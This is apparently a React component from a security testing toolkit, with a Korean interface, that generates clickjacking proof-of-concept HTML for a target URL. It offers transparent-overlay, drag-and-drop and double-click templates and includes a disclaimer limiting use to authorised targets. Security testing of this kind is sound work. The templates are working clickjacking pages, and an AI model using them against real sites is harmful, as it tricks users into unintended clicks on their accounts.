import { useState } from 'react'
import { DISCLAIMER, Note, Pick, TextInput, Readout } from './shared'

const TEMPLATES = [
  { id: 'overlay', label: '투명 오버레이' },
  { id: 'drag', label: '드래그앤드롭' },
  { id: 'double', label: '더블클릭' },
]

export function ClickjackingPoCBuilder() {
  const [url, setUrl] = useState('')
  const [top, setTop] = useState('120')
  const [left, setLeft] = useState('160')
  const [template, setTemplate] = useState('overlay')
  const target = url.trim() || 'https://TARGET'
  const safeTarget = target.replace(/&/g, '&amp;').replace(/"/g, '&quot;').replace(/</g, '&lt;')
  const position = `top:${Number(top) || 0}px;left:${Number(left) || 0}px`
  const frame = `<iframe src="${safeTarget}" style="position:absolute;${position};width:420px;height:320px;border:0;${template === 'overlay' ? 'opacity:0.01;z-index:2' : 'z-index:1'}"></iframe>`
  const html = template === 'overlay'
    ? `<!doctype html><meta charset="utf-8"><h2>승인된 대상에서만 사용하는 클릭재킹 진단</h2><div style="position:absolute;${position};z-index:1;width:420px;height:320px;display:grid;place-items:center;background:#eee"><button style="font-size:24px">미끼 버튼</button></div>${frame}`
    : template === 'drag'
      ? `<!doctype html><meta charset="utf-8"><h2>드래그앤드롭 클릭재킹 진단</h2><p>사용자가 드래그하도록 유도하는 동안 겹친 대상 iframe의 드래그 가능 영역과 반응을 관찰합니다.</p><div style="position:relative;width:420px;height:320px"><div style="position:absolute;z-index:0">여기로 드래그하세요</div>${frame}</div>`
      : `<!doctype html><meta charset="utf-8"><h2>더블클릭 클릭재킹 진단</h2><p>첫 클릭 후 같은 위치의 미끼를 대상 프레임으로 바꾸고, 두 번째 클릭의 적중 위치가 달라지는 패턴을 점검합니다.</p><button id="bait" style="position:absolute;${position};width:420px;height:320px">두 번 클릭</button><script>document.getElementById('bait').addEventListener('click',()=>{document.getElementById('bait').outerHTML=${JSON.stringify(frame)}},{once:true})</script>`

  return <div className="payload-builder">
    <Note>{DISCLAIMER} 실행 가능한 PoC는 본인이 통제하거나 명시적으로 승인받은 대상에만 사용하세요.</Note>
    <p className="payload-builder-hint">대상 프레임이 정책으로 차단되지 않는지 확인하는 승인된 UI 보안 진단용 템플릿입니다. 미리보기는 스크립트 권한을 제한한 격리 iframe에서 동작합니다.</p>
    <TextInput label="대상 URL" value={url} onChange={setUrl} placeholder="https://example.com/account" />
    <Pick label="PoC 템플릿" value={template} onChange={setTemplate} options={TEMPLATES} />
    {template === 'overlay' && <><TextInput label="미끼/iframe top (px)" value={top} onChange={setTop} /><TextInput label="미끼/iframe left (px)" value={left} onChange={setLeft} /></>}
    <Readout title="Clickjacking PoC HTML" value={html} wrap="anywhere" />
    <div className="clickjacking-preview">
      <div className="clickjacking-preview-label">iframe PoC 미리보기</div>
      {url.trim() ? <iframe key={`${target}-${template}-${top}-${left}`} srcDoc={html} className="clickjacking-preview-frame" sandbox="allow-scripts" referrerPolicy="no-referrer" title="Clickjacking PoC 미리보기" /> : <div className="clickjacking-preview-placeholder">대상 URL을 입력하면 템플릿 미리보기가 표시됩니다.</div>}
    </div>
  </div>
}

export default ClickjackingPoCBuilder
